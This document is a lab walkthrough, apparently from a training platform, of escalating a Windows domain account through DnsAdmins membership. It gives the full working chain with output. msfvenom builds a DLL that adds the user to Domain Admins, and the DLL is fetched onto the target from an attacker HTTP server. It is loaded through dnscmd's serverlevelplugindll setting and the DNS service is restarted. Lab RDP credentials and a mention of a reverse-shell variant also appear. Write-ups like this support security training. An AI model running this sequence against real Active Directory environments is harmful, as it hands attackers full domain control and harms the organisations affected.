## Leveraging DnsAdmins Access


```bash
msfvenom -p windows/x64/exec cmd='net group "domain admins" netadm /add /domain' -f dll -o adduser.dll
```

#### Starting Local HTTP Server

```bash
python3 -m http.server 7777
```

let start  rdp
```bash
xfreerdp /v:10.129.43.42 /u:'netadm' /p:'HTB_@cademy_stdnt!'``
```

#### Downloading File to Target

```bash
wget "http://10.10.14.3:7777/adduser.dll" -outfile "adduser.dll"
```


Let's first see what happens if we use the `dnscmd` utility to load a custom DLL with a non-privileged user.

#### Loading DLL as Non-Privileged User

```bash
C:\htb> dnscmd.exe /config /serverlevelplugindll C:\Users\netadm\Desktop\adduser.dll

DNS Server failed to reset registry property.
    Status = 5 (0x00000005)
Command failed: ERROR_ACCESS_DENIED
```

As expected, attempting to execute this command as a normal user isn't successful. Only members of the `DnsAdmins` group are permitted to do this.

#### Loading DLL as Member of DnsAdmins

```bash
C:\htb> Get-ADGroupMember -Identity DnsAdmins
```

```output

distinguishedName : CN=netadm,CN=Users,DC=INLANEFREIGHT,DC=LOCAL
name              : netadm
objectClass       : user
objectGUID        : 1a1ac159-f364-4805-a4bb-7153051a8c14
SamAccountName    : netadm
SID               : S-1-5-21-669053619-2741956077-1013132368-1109
```

#### Loading Custom DLL

After confirming group membership in the `DnsAdmins` group, we can re-run the command to load a custom DLL.

```bash
dnscmd.exe /config /serverlevelplugindll C:\Users\netadm\Desktop\adduser.dll
```

```output
Registry property serverlevelplugindll successfully reset.
Command completed successfully.
```
Only the `dnscmd` utility can be used by members of the `DnsAdmins` group, as they do not directly have permission on the registry key.


#### Finding User's SID

First, we need our user's SID.

```bash
C:\htb> wmic useraccount where name="netadm" get sid
```

```output
SID
S-1-5-21-669053619-2741956077-1013132368-1109
```

#### Checking Permissions on DNS Service

Once we have the user's SID, we can use the `sc` command to check permissions on the service. Per this [article](https://www.winhelponline.com/blog/view-edit-service-permissions-windows/), we can see that our user has `RPWP` permissions which translate to `SERVICE_START` and `SERVICE_STOP`, respectively

```bash
C:\htb> sc.exe sdshow DNS
```

```bash
D:(A;;CCLCSWLOCRRC;;;IU)(A;;CCLCSWLOCRRC;;;SU)(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;SO)(A;;RPWP;;;S-1-5-21-669053619-2741956077-1013132368-1109)S:(AU;FA;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;WD)

```

#### Stopping the DNS Service

After confirming these permissions, we can issue the following commands to stop and start the service

```bash
sc stop dns
```

#### Starting the DNS Service

```bash
sc start dns
```

#### Confirming Group Membership

If all goes to plan, our account will be added to the Domain Admins group or receive a reverse shell if our custom DLL was made to give us a connection back.

```bash
C:\htb> net group "Domain Admins" /dom
```

```output
Group name     Domain Admins
Comment        Designated administrators of the domain

Members

-------------------------------------------------------------------------------
Administrator            netadm
The command completed successfully.

```

now logoff  the victim machine to see the effect

so when we again  xfreerdp

```bash
xfreerdp /v:10.129.43.42 /u:'netadm' /p:'HTB_@cademy_stdnt!'  
```

so when we go to 

```bash
cd c:\Users\Administrator\Desktop\DnsAdmins
```

```bash
type flag.txt

Dll_abus3_ftw!
```







